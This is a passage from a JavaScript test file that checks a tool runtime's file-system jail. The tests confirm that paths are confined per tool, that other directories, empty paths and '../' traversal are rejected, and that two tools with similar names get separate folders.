    win.__unlockP = win.ToolAPI.lockParent();
    await win.Phone.fs.write('notes/a.txt', 'hi');
    await win.Phone.fs.read('notes/a.txt');
    const w = calls.find(c => c[0] === 'write')[1];
    assert.equal(w.directory, 'DATA');
    assert.match(w.path, /^tools\/[a-z0-9._-]+\/notes\/a\.txt$/);
    await assert.rejects(() => win.Phone.fs.read('a.txt', { directory: 'DOCUMENTS' }), /directory/i);
    await assert.rejects(() => win.Phone.fs.read('../other/a.txt'));
    await assert.rejects(() => win.Phone.fs.read(''));
    win.__unlockP();
  });

  it('Shelf.fs inherits the jail', async () => {
    const { win, calls } = fsWin();
    const api = win.ToolAPI.seal(win, { app: 'file:a.html' });
    await api.Shelf.fs.write('x.txt', '1');
    assert.match(calls[0][1].path, /^tools\/a\.html-[0-9a-f]+\/x\.txt$/);
  });

  it('two tools never share a folder', async () => {
    const { win, calls } = fsWin();
    const a = win.ToolAPI.seal(win, { app: 'file:a.html' });
    const b = win.ToolAPI.seal(win, { app: 'file:A.html' });
    await a.Phone.fs.write('x.txt', '1');
    await b.Phone.fs.write('x.txt', '2');
    const paths = calls.filter(c => c[0] === 'write').map(c => c[1].path);
    assert.notEqual(paths[0], paths[1]);
  });
});
